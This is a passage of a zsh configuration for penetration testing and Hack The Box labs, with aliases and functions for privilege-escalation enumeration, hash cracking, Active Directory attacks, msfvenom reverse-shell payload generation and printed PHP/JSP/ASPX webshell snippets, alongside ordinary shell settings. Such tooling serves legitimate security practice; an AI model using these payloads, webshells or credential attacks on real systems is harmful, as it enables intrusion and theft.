            curl -sL https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -o /tmp/LinEnum.sh
            chmod +x /tmp/LinEnum.sh
            echo -e "${C_NEON}Saved: /tmp/LinEnum.sh${__R}"
            ;;
        pspy)
            echo -e "${C_PULSE}[*] Downloading pspy64${__R}"
            curl -sL https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64 -o /tmp/pspy64
            chmod +x /tmp/pspy64
            echo -e "${C_NEON}Saved: /tmp/pspy64${__R}"
            ;;
        *)
            echo -e "${C_GHOST}Options: linpeas winpeas linenum pspy${__R}"
            ;;
    esac
}

# SUID finder
alias suid='find / -perm -4000 -type f 2>/dev/null'
alias sgid='find / -perm -2000 -type f 2>/dev/null'
alias worldwrite='find / -perm -o+w -type f 2>/dev/null | grep -v proc'
alias caps='getcap -r / 2>/dev/null'
alias sudocheck='sudo -l'
alias croncheck='cat /etc/cron* /etc/at* /var/spool/cron/crontabs/* 2>/dev/null'
alias netcon='ss -tulnp'
alias netconall='ss -tulnpa'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 14 — HASH & CRYPTO TOOLS
# ─────────────────────────────────────────────────────────────────────────────

# Identify hash type
hashid_check() {
    local h="$1"
    [[ -z "$h" ]] && echo -e "${C_GHOST}Usage: hid <hash>${__R}" && return
    echo "$h" | hashid
}
alias hid='hashid_check'

# Crack with hashcat
crack() {
    local hash="$1"
    local mode="${2:-0}"
    local wl="${3:-$ROCKYOU}"
    [[ -z "$hash" ]] && echo -e "${C_GHOST}Usage: crack <hash> [mode] [wordlist]${__R}" && return
    echo -e "${C_FLAME}${__B}[!] Cracking (mode ${mode}) → ${hash}${__R}"
    hashcat -m "$mode" "$hash" "$wl" --force
}

# John the Ripper
john_crack() {
    local file="$1"
    local wl="${2:-$ROCKYOU}"
    echo -e "${C_FLAME}${__B}[!] John cracking → ${file}${__R}"
    john "$file" --wordlist="$wl"
    john "$file" --show
}
alias jc='john_crack'

# SSH key cracker
ssh_crack() {
    local key="$1"
    echo -e "${C_FLAME}[!] Cracking SSH key → ${key}${__R}"
    ssh2john "$key" > /tmp/ssh.hash && john /tmp/ssh.hash --wordlist="$ROCKYOU"
}

# Hash quickly
alias md5h='echo -n "$1" | md5sum'
alias sha1h='echo -n "$1" | sha1sum'
alias sha256h='echo -n "$1" | sha256sum'

# Base64
alias b64e='base64'
alias b64d='base64 -d'

# URL encode/decode
urle() { python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$1"; }
urld() { python3 -c "import urllib.parse,sys; print(urllib.parse.unquote(sys.argv[1]))" "$1"; }

# Hex encode/decode
hexe() { echo -n "$1" | xxd -p | tr -d '\n'; echo; }
hexd() { echo "$1" | xxd -r -p; echo; }

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 15 — SMB / LDAP / KERBEROS (AD ATTACKS)
# ─────────────────────────────────────────────────────────────────────────────

# SMB enum
smbenum() {
    local ip="${1:-$TARGET}"
    echo -e "${C_PULSE}${__B}[*] SMB enum → ${ip}${__R}"
    enum4linux-ng -A "$ip" 2>/dev/null || enum4linux -A "$ip"
}

# Crackmapexec shortcuts
alias cme='crackmapexec smb'
alias cme-ssh='crackmapexec ssh'
alias cme-winrm='crackmapexec winrm'

# Impacket tools
alias getusers='impacket-GetADUsers -all -no-pass'
alias gettgt='impacket-getTGT'
alias secretsdump='impacket-secretsdump'
alias psexec='impacket-psexec'
alias wmiexec='impacket-wmiexec'
alias smbclient_i='impacket-smbclient'

# Bloodhound ingestor
alias bhound='bloodhound-python -c All -ns $TARGET'

# Kerbrute
alias kerbrute_users='kerbrute userenum --dc $TARGET -d'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 16 — LOOT & NOTES
# ─────────────────────────────────────────────────────────────────────────────

# Save loot
loot() {
    local name="$1"
    local content="$2"
    mkdir -p "$PHANTOM_LOOT_DIR"
    if [[ -z "$content" ]]; then
        # pipe mode: echo 'hash' | loot admin_hash
        cat > "$PHANTOM_LOOT_DIR/${name}_$(date +%s).txt"
    else
        echo "$content" >> "$PHANTOM_LOOT_DIR/${name}.txt"
    fi
    echo -e "${C_NEON}[+] Saved to loot/${name}${__R}"
}

# View loot
lootls() {
    echo -e "${C_PLASMA}${__B}=== LOOT ===${__R}"
    ls -la "$PHANTOM_LOOT_DIR/" 2>/dev/null || echo -e "${C_GHOST}Empty${__R}"
}

# Quick note
note() {
    mkdir -p "$PHANTOM_NOTES_DIR"
    local file="$PHANTOM_NOTES_DIR/$(date +%Y%m%d).md"
    echo "## $(date '+%H:%M') — $*" >> "$file"
    echo -e "${C_NEON}[+] Note saved → ${file}${__R}"
}

# View today's notes
notes() {
    local file="$PHANTOM_NOTES_DIR/$(date +%Y%m%d).md"
    if [[ -f "$file" ]]; then
        cat "$file"
    else
        echo -e "${C_GHOST}No notes for today.${__R}"
    fi
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 17 — NETWORK UTILITIES
# ─────────────────────────────────────────────────────────────────────────────

alias myip='myip'
alias extip='curl -s ifconfig.me; echo'
alias ip4='ip -4 addr'
alias ip6='ip -6 addr'
alias ifconfig-short='ip -br addr'
alias routes='ip route'
alias arp_scan='sudo arp-scan -l'
alias netdiscover_scan='sudo netdiscover -r'

# Ping sweep (quick)
pingsweep() {
    local subnet="${1:-192.168.1}"
    echo -e "${C_PULSE}[*] Ping sweep → ${subnet}.0/24${__R}"
    for i in $(seq 1 254); do
        (ping -c 1 -W 1 "${subnet}.${i}" &>/dev/null && echo -e "${C_NEON}  UP: ${subnet}.${i}${__R}") &
    done
    wait
}

# Port check
portcheck() {
    local host="${1:-$TARGET}"
    local port="$2"
    timeout 2 bash -c ">/dev/tcp/${host}/${port}" 2>/dev/null \
        && echo -e "${C_NEON}[+] ${host}:${port} OPEN${__R}" \
        || echo -e "${C_BLOOD}[-] ${host}:${port} CLOSED/FILTERED${__R}"
}
alias pc='portcheck'

# Tcpdump shortcuts
alias sniff='sudo tcpdump -i tun0 -n'
alias sniff_eth='sudo tcpdump -i eth0 -n'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 18 — FILE & PAYLOAD HELPERS
# ─────────────────────────────────────────────────────────────────────────────

# MSFvenom payloads
msfv() {
    local os="${1:-linux}"
    local ip="${2:-$(myip)}"
    local port="${3:-4444}"

    case "$os" in
        linux)
            echo -e "${C_PULSE}[*] Generating Linux ELF...${__R}"
            msfvenom -p linux/x64/shell_reverse_tcp LHOST="$ip" LPORT="$port" -f elf -o /tmp/shell.elf
            chmod +x /tmp/shell.elf
            echo -e "${C_NEON}Saved: /tmp/shell.elf${__R}"
            ;;
        win|windows)
            echo -e "${C_PULSE}[*] Generating Windows EXE...${__R}"
            msfvenom -p windows/x64/shell_reverse_tcp LHOST="$ip" LPORT="$port" -f exe -o /tmp/shell.exe
            echo -e "${C_NEON}Saved: /tmp/shell.exe${__R}"
            ;;
        php)
            echo -e "${C_PULSE}[*] Generating PHP webshell...${__R}"
            msfvenom -p php/reverse_php LHOST="$ip" LPORT="$port" -f raw -o /tmp/shell.php
            echo -e "${C_NEON}Saved: /tmp/shell.php${__R}"
            ;;
        asp)
            echo -e "${C_PULSE}[*] Generating ASP webshell...${__R}"
            msfvenom -p windows/shell_reverse_tcp LHOST="$ip" LPORT="$port" -f asp -o /tmp/shell.asp
            echo -e "${C_NEON}Saved: /tmp/shell.asp${__R}"
            ;;
        *)
            echo -e "${C_GHOST}Options: linux win php asp${__R}"
            ;;
    esac
}

# Quick webshell
webshell() {
    echo -e "${C_PULSE}${__B}Webshell snippets:${__R}"
    echo ""
    echo -e "${C_PLASMA}[PHP]:${__R}"
    echo -e "${C_NEON}  <?php system(\$_GET['cmd']); ?>${__R}"
    echo -e "${C_NEON}  <?php echo shell_exec(\$_REQUEST['cmd']); ?>${__R}"
    echo -e "${C_NEON}  <?php passthru(\$_POST['c']); ?>${__R}"
    echo ""
    echo -e "${C_PLASMA}[JSP]:${__R}"
    echo -e "${C_NEON}  <% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>${__R}"
    echo ""
    echo -e "${C_PLASMA}[ASPX]:${__R}"
    echo -e "${C_NEON}  <%@ Page Language=\"C#\" %><% Response.Write(new System.Diagnostics.Process(){StartInfo=new System.Diagnostics.ProcessStartInfo(\"cmd.exe\",\"/c \"+Request[\"c\"])...%>${__R}"
}

# Find file by name on target (for local FS)
ff() { find / -name "*${1}*" 2>/dev/null | grep -v proc; }

# Strings on binary
alias strb='strings -n 8'

# File type check
alias ftype='file'

# Decompress everything
alias decomp='extract'

# xxd hex dump
alias hd='xxd'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 19 — EXPLOIT & RESEARCH
# ─────────────────────────────────────────────────────────────────────────────

# SearchSploit
alias ss='searchsploit'
alias ssm='searchsploit -m'  # mirror exploit to current dir
alias sse='searchsploit -x'  # examine
alias ssu='searchsploit -u'  # update

# ExploitDB
edb() {
    local term="$*"
    echo -e "${C_PULSE}[*] Searching ExploitDB: ${term}${__R}"
    searchsploit "$term"
}

# GTFObins quick lookup
gtfo() {
    local bin="$1"
    echo -e "${C_PULSE}[*] GTFObins: https://gtfobins.github.io/gtfobins/${bin}/${__R}"
    curl -s "https://gtfobins.github.io/gtfobins/${bin}/" 2>/dev/null | \
        grep -o 'class="[a-z]*">[^<]*' | sed 's/class="[a-z]*">//' | head -40 \
        || echo -e "${C_GHOST}Open: https://gtfobins.github.io/gtfobins/${bin}/${__R}"
}

# CVE search
cve() {
    local term="$1"
    echo -e "${C_PULSE}[*] NIST NVD: https://nvd.nist.gov/vuln/search/results?query=${term}${__R}"
    xdg-open "https://nvd.nist.gov/vuln/search/results?query=${term}" 2>/dev/null || true
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 20 — TMUX SESSION MANAGER
# ─────────────────────────────────────────────────────────────────────────────

# Start a HTB tmux layout
htb_layout() {
    local box="${1:-htb}"
    tmux new-session -d -s "$box" -x 220 -y 50 2>/dev/null || true

    # Window 1: Shell
    tmux rename-window -t "$box:0" "shell"

    # Window 2: Nmap
    tmux new-window -t "$box" -n "nmap"

    # Window 3: Web
    tmux new-window -t "$box" -n "web"

    # Window 4: Exploit
    tmux new-window -t "$box" -n "exploit"

    # Window 5: Listener split
    tmux new-window -t "$box" -n "catch"
    tmux split-window -t "$box:catch" -h

    # Go back to first window
    tmux select-window -t "$box:shell"

    tmux attach-session -t "$box" 2>/dev/null || tmux switch-client -t "$box"
    echo -e "${C_NEON}[+] HTB layout started: ${box}${__R}"
}
alias htb='htb_layout'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 21 — GENERAL QOL ALIASES
# ─────────────────────────────────────────────────────────────────────────────

# Navigation
alias ..='cd ..'
alias ...='cd ../..'
alias ....='cd ../../..'
alias ~='cd ~'

# Listing
alias ls='ls --color=auto'
alias ll='ls -lah --color=auto'
alias la='ls -A --color=auto'
alias lt='ls -lath --color=auto'
alias lsize='ls -laSh --color=auto'

# Safer defaults
alias rm='rm -i'
alias cp='cp -i'
alias mv='mv -i'

# Grep with color
alias grep='grep --color=auto'
alias egrep='egrep --color=auto'
alias fgrep='fgrep --color=auto'

# Tail/cat
alias tf='tail -f'
alias tf100='tail -f -n 100'
alias catn='cat -n'

# Disk
alias df='df -h'
alias du='du -sh'
alias dua='du -ah --max-depth=1 | sort -rh | head -20'

# Process
alias psa='ps aux'
alias psg='ps aux | grep'
alias top='htop 2>/dev/null || top'

# Network
alias pint='ping -c 4'
alias wget='wget --no-check-certificate'
alias curl='curl -k'

# Permissions
alias 755='chmod 755'
alias 644='chmod 644'
alias 777='chmod 777'

# Misc
alias cls='clear'
alias h='history'
alias hg='history | grep'
alias j='jobs'
alias reload='source ~/.zshrc'
alias zshrc='$EDITOR ~/.zshrc'
alias path='echo $PATH | tr ":" "\n"'
alias now='date +"%Y-%m-%d %H:%M:%S"'
alias epoch='date +%s'

# Sudo last command
alias please='sudo !!'
alias fuck='sudo !!'

# Python
alias py='python3'
alias py2='python2'
alias pyi='python3 -c'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 22 — FZF INTEGRATION
# ─────────────────────────────────────────────────────────────────────────────

if command -v fzf &>/dev/null; then
    export FZF_DEFAULT_OPTS="
        --color=bg+:#1a1a2e,bg:#0d0d1a,spinner:#00ffb4,hl:#b400ff
        --color=fg:#e6e6fa,header:#b400ff,info:#00c8ff,pointer:#ff5020
        --color=marker:#c8ff00,fg+:#ffffff,prompt:#00ffb4,hl+:#ff5020
        --border=rounded
        --prompt='  ❯ '
        --pointer='◈'
        --marker='●'
        --height=60%
        --reverse
    "

    export FZF_DEFAULT_COMMAND='find . -type f 2>/dev/null'
    export FZF_CTRL_T_COMMAND="$FZF_DEFAULT_COMMAND"
    export FZF_ALT_C_OPTS="--preview 'ls {}'"

    # fzf key bindings and completion
    source /usr/share/doc/fzf/examples/key-bindings.zsh 2>/dev/null || true
    source /usr/share/doc/fzf/examples/completion.zsh 2>/dev/null || true
    source ~/.fzf.zsh 2>/dev/null || true

    # Fuzzy search history
    fh() {
        eval $( ([ -n "$ZSH_NAME" ] && fc -l 1 || history) | fzf +s --tac | sed 's/ *[0-9]* *//')
    }

    # Fuzzy cd
    fcd() {
        local dir
        dir=$(find ${1:-.} -type d 2>/dev/null | fzf +m) && cd "$dir"
    }

    # Fuzzy kill
    fkill() {
        local pid
        pid=$(ps aux | fzf -m | awk '{print $2}')
        [[ -n "$pid" ]] && echo "$pid" | xargs kill -${1:-9}
    }
fi

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 23 — ZSH OPTIONS & COMPLETION
# ─────────────────────────────────────────────────────────────────────────────

setopt AUTO_CD
setopt CORRECT
setopt GLOB_DOTS
setopt EXTENDED_GLOB
setopt NO_CASE_GLOB
setopt NUMERIC_GLOB_SORT
setopt AUTO_PUSHD
setopt PUSHD_IGNORE_DUPS
setopt PUSHD_SILENT

# Completion
autoload -Uz compinit
compinit

zstyle ':completion:*' menu select
zstyle ':completion:*' matcher-list 'm:{a-zA-Z}={A-Za-z}'
zstyle ':completion:*' list-colors "${(s.:.)LS_COLORS}"
zstyle ':completion:*:descriptions' format '%F{purple}-- %d --%f'
zstyle ':completion:*:warnings' format '%F{red}No matches%f'
zstyle ':completion:*' group-name ''
zstyle ':completion:*' use-cache on
zstyle ':completion:*' cache-path "$HOME/.zsh_cache"

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 24 — KEY BINDINGS
# ─────────────────────────────────────────────────────────────────────────────

bindkey -e   # Emacs keys
bindkey '^[[A' history-substring-search-up
bindkey '^[[B' history-substring-search-down
bindkey '^[[H' beginning-of-line
bindkey '^[[F' end-of-line
bindkey '^[[3~' delete-char
bindkey '^H' backward-delete-word
bindkey '^[[1;5C' forward-word
bindkey '^[[1;5D' backward-word

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 25 — PHANTOM HELP SYSTEM
# ─────────────────────────────────────────────────────────────────────────────

phantom() {
    local W='\033[38;2;230;230;250m'
    local P='\033[38;2;180;0;255m'
    local N='\033[38;2;0;255;180m'
    local C='\033[38;2;0;200;255m'
    local F='\033[38;2;255;80;30m'
    local A='\033[38;2;200;255;0m'
    local G='\033[38;2;60;60;90m'
    local R='\033[0m'
    local B='\033[1m'

    echo ""
    echo -e "${G}  ┌──────────────────────────────────────────────────────────┐${R}"
    echo -e "${G}  │${R}  ${P}${B}PHANTOM SHELL — Command Reference${R}                        ${G}│${R}"
    echo -e "${G}  ├──────────────────┬───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}TARGET${R}           ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}t <ip>${R}           ${G}│${R}  Set current target IP                   ${G}│${R}"
    echo -e "${G}  │${R}  ${N}tc${R}               ${G}│${R}  Clear target                            ${G}│${R}"
    echo -e "${G}  ├──────────────────┼───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}SCANNING${R}         ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}nq [ip]${R}          ${G}│${R}  Quick nmap scan                         ${G}│${R}"
    echo -e "${G}  │${R}  ${N}nf [ip]${R}          ${G}│${R}  Full TCP -p- scan                       ${G}│${R}"
    echo -e "${G}  │${R}  ${N}nd [ip] [ports]${R}  ${G}│${R}  Deep nmap with scripts                  ${G}│${R}"
    echo -e "${G}  │${R}  ${N}nu [ip]${R}          ${G}│${R}  UDP top-200 scan                        ${G}│${R}"
    echo -e "${G}  │${R}  ${N}nv [ip]${R}          ${G}│${R}  Vulnerability scan                      ${G}│${R}"
    echo -e "${G}  ├──────────────────┼───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}WEB ENUM${R}         ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}gbd [url] [wl]${R}   ${G}│${R}  Gobuster dir scan                       ${G}│${R}"
    echo -e "${G}  │${R}  ${N}gbv <dom> [ip]${R}   ${G}│${R}  Gobuster vhost scan                     ${G}│${R}"
    echo -e "${G}  │${R}  ${N}gbs <domain>${R}     ${G}│${R}  Gobuster DNS enum                       ${G}│${R}"
    echo -e "${G}  │${R}  ${N}fbust [url]${R}      ${G}│${R}  Feroxbuster recursive                   ${G}│${R}"
    echo -e "${G}  ├──────────────────┼───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}SHELLS${R}           ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}revshell [ip] [p]${R}${G}│${R}  Reverse shell payload list              ${G}│${R}"
    echo -e "${G}  │${R}  ${N}upgrade${R}          ${G}│${R}  Shell upgrade cheatsheet                ${G}│${R}"
    echo -e "${G}  │${R}  ${N}l [port]${R}         ${G}│${R}  Start nc listener                      ${G}│${R}"
    echo -e "${G}  │${R}  ${N}sv [port] [dir]${R}  ${G}│${R}  Python HTTP server                      ${G}│${R}"
    echo -e "${G}  │${R}  ${N}smb [dir]${R}        ${G}│${R}  Impacket SMB server                     ${G}│${R}"
    echo -e "${G}  ├──────────────────┼───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}HASHING / CREDS${R}  ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}hid <hash>${R}       ${G}│${R}  Identify hash type                      ${G}│${R}"
    echo -e "${G}  │${R}  ${N}crack <h> [m] [w]${R}${G}│${R}  Hashcat crack                           ${G}│${R}"
    echo -e "${G}  │${R}  ${N}jc <file> [wl]${R}   ${G}│${R}  John the Ripper crack                   ${G}│${R}"
    echo -e "${G}  │${R}  ${N}b64e / b64d${R}      ${G}│${R}  Base64 encode / decode                  ${G}│${R}"
    echo -e "${G}  ├──────────────────┼───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}PRIVESC${R}          ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}getpe <tool>${R}     ${G}│${R}  Get linpeas/winpeas/linenum/pspy         ${G}│${R}"
    echo -e "${G}  │${R}  ${N}suid / sgid${R}      ${G}│${R}  Find SUID/SGID binaries                 ${G}│${R}"
    echo -e "${G}  │${R}  ${N}caps${R}             ${G}│${R}  Find capabilities                       ${G}│${R}"
    echo -e "${G}  │${R}  ${N}gtfo <bin>${R}       ${G}│${R}  GTFObins lookup                         ${G}│${R}"
    echo -e "${G}  ├──────────────────┼───────────────────────────────────────┤${R}"
    echo -e "${G}  │${R}  ${A}${B}WORKSPACE${R}        ${G}│${R}                                            ${G}│${R}"
    echo -e "${G}  │${R}  ${N}box <name>${R}       ${G}│${R}  Create HTB box folder structure         ${G}│${R}"
    echo -e "${G}  │${R}  ${N}htb <name>${R}       ${G}│${R}  Start tmux HTB layout                   ${G}│${R}"
    echo -e "${G}  │${R}  ${N}note <text>${R}      ${G}│${R}  Save quick note                         ${G}│${R}"
    echo -e "${G}  │${R}  ${N}notes${R}            ${G}│${R}  View today's notes                      ${G}│${R}"
    echo -e "${G}  │${R}  ${N}vpn <file>${R}       ${G}│${R}  Connect VPN                             ${G}│${R}"
    echo -e "${G}  └──────────────────┴───────────────────────────────────────┘${R}"
    echo -e "  ${G}Variables: ${N}\$TARGET${G} = current target  ${N}\$ROCKYOU${G} = rockyou.txt${R}"
    echo ""
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 26 — LS_COLORS & SYNTAX HIGHLIGHT
# ─────────────────────────────────────────────────────────────────────────────

export LS_COLORS='rs=0:di=01;34:ln=01;36:mh=00:pi=40;33:so=01;35:do=01;35:bd=40;33;01:cd=40;33;01:or=40;31;01:mi=00:su=37;41:sg=30;43:ca=00:tw=30;42:ow=34;42:st=37;44:ex=01;32:*.tar=01;31:*.tgz=01;31:*.zip=01;31:*.gz=01;31:*.bz2=01;31:*.sh=01;32:*.py=01;33:*.rb=01;31:*.pl=01;35:*.php=01;35:*.html=00;33:*.xml=00;33:*.json=00;33:*.md=00;36:*.pdf=00;31:*.png=00;35:*.jpg=00;35:'

# ZSH syntax highlighting colors (cyberpunk palette)
typeset -A ZSH_HIGHLIGHT_STYLES
ZSH_HIGHLIGHT_STYLES[command]='fg=#00ffb4,bold'
ZSH_HIGHLIGHT_STYLES[builtin]='fg=#00c8ff,bold'
ZSH_HIGHLIGHT_STYLES[alias]='fg=#b400ff,bold'
ZSH_HIGHLIGHT_STYLES[function]='fg=#b400ff'
ZSH_HIGHLIGHT_STYLES[path]='fg=#e6e6fa,underline'
ZSH_HIGHLIGHT_STYLES[globbing]='fg=#c8ff00'
ZSH_HIGHLIGHT_STYLES[single-quoted-argument]='fg=#ff5020'
ZSH_HIGHLIGHT_STYLES[double-quoted-argument]='fg=#ff5020'
ZSH_HIGHLIGHT_STYLES[dollar-quoted-argument]='fg=#ffa500'
ZSH_HIGHLIGHT_STYLES[comment]='fg=#3c3c5a,italic'
ZSH_HIGHLIGHT_STYLES[unknown-token]='fg=#dc1e3c,bold'
ZSH_HIGHLIGHT_STYLES[reserved-word]='fg=#00c8ff'
ZSH_HIGHLIGHT_STYLES[redirection]='fg=#c8ff00,bold'
ZSH_HIGHLIGHT_STYLES[commandseparator]='fg=#ff5020,bold'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 27 — FINAL INIT
# ─────────────────────────────────────────────────────────────────────────────

# Init zoxide if available
command -v zoxide &>/dev/null && eval "$(zoxide init zsh)"

# Init starship — disabled (using custom phantom prompt)
# eval "$(starship init zsh)"

# Init thefuck if available
# eval "$(thefuck --alias)"

# Load local overrides
[[ -f "$HOME/.zshrc.local" ]] && source "$HOME/.zshrc.local"

# ─────────────────────────────────────────────────────────────────────────────
#  END — phantom shell loaded. type 'phantom' for help.
# ─────────────────────────────────────────────────────────────────────────────
